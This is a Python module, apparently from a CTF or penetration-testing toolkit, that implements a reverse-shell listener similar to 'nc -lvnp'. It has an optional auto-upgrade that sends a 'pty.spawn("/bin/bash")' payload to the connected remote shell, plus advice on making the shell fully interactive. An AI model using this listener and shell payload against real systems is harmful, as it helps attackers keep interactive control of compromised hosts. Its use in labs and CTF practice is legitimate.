"""Multi-threaded socket listener with optional PTY auto-upgrade.

Designed to behave like a tiny `nc -lvnp` with two extras:

    * --upgrade: as soon as a connection lands, send a canned
      `python3 -c 'pty.spawn("/bin/bash")'` payload to immediately
      upgrade the remote shell to a PTY.
    * Graceful Ctrl+C: SIGINT shuts down the listener and any spawned
      threads cleanly, without dumping a traceback in the user's face.

This is intentionally a *single-connection* listener: most CTF use is
one shell at a time, and supporting persistent multi-shell mode would
require a full session multiplexer (out of scope for v1).

The proxy uses two daemon threads (socket->stdout and stdin->socket)
rather than `select.select`, because select() does not work with
`sys.stdin` on Windows. Threads are daemon=True so they die with the
main thread on Ctrl+C.
"""

import socket
import sys
import threading

from core import ui

# The remote side runs this verbatim - it MUST be a single line and
# rely only on the standard library.
DEFAULT_UPGRADE = "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'\n"


class ReverseListener:
    """Block on accept(), then proxy stdin <-> socket bidirectionally."""

    def __init__(self, host, port, upgrade=False, upgrade_payload=None):
        self.host = host
        self.port = port
        self.upgrade = upgrade
        self.upgrade_payload = upgrade_payload or DEFAULT_UPGRADE
        self._stop = threading.Event()
        self._sock = None
        self._conn = None

    # --- Public API --------------------------------------------------------

    def serve(self):
        """Listen until Ctrl+C or the remote disconnects."""
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        try:
            self._sock.bind((self.host, self.port))
        except OSError as exc:
            ui.error(f"Could not bind {self.host}:{self.port} -> {exc}")
            return

        self._sock.listen(1)
        ui.success(f"Listening on {self.host}:{self.port} (Ctrl+C to quit)")

        try:
            self._conn, addr = self._sock.accept()
            ui.success(f"Connection from {addr[0]}:{addr[1]}")

            if self.upgrade:
                ui.info("Sending PTY upgrade payload...")
                try:
                    self._conn.sendall(self.upgrade_payload.encode())
                    ui.info("Tip: run `stty raw -echo; fg` locally for full interactivity.")
                except OSError as exc:
                    ui.warn(f"Upgrade send failed: {exc}")

            self._proxy()

        except KeyboardInterrupt:
            # Pretty Ctrl+C: handled here so the message lands AFTER any
            # in-flight readline state, not in the middle of it.
            ui.warn("Interrupted - closing listener.")
        finally:
            self._stop.set()
            self._cleanup()

    # --- Internals ---------------------------------------------------------

    def _proxy(self):
        """Bidirectional stdin <-> socket relay using two daemon threads.

        Why two threads instead of select(): on Windows, select() does
        not accept `sys.stdin` (only socket fds). Threads work the same
        on every platform.
        """
        sock = self._conn

        t_recv = threading.Thread(target=self._sock_to_stdout, args=(sock,), daemon=True)
        t_send = threading.Thread(target=self._stdin_to_sock, args=(sock,), daemon=True)
        t_recv.start()
        t_send.start()

        # Park the main thread on the stop event so KeyboardInterrupt is
        # delivered here (CPython routes SIGINT to the main thread).
        try:
            while not self._stop.is_set():
                self._stop.wait(timeout=0.5)
        except KeyboardInterrupt:
            self._stop.set()
            raise

    def _sock_to_stdout(self, sock):
        try:
            while not self._stop.is_set():
                data = sock.recv(4096)
                if not data:
                    break
                # Write raw bytes - we don't know the remote encoding.
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
        except OSError:
            pass
        finally:
            if not self._stop.is_set():
                ui.warn("Remote closed the connection. Press Enter to exit.")
            self._stop.set()

    def _stdin_to_sock(self, sock):
        try:
            while not self._stop.is_set():
                line = sys.stdin.readline()
                if not line:
                    # stdin EOF - propagate WR-shutdown to the remote.
                    try:
                        sock.shutdown(socket.SHUT_WR)
                    except OSError:
                        pass
                    break
                try:
                    sock.sendall(line.encode())
                except OSError:
                    break
        finally:
            self._stop.set()

    def _cleanup(self):
        for s in (self._conn, self._sock):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass


def listen(host, port, upgrade=False):
    """Module-level convenience wrapper used by the CLI."""
    ReverseListener(host=host, port=port, upgrade=upgrade).serve()
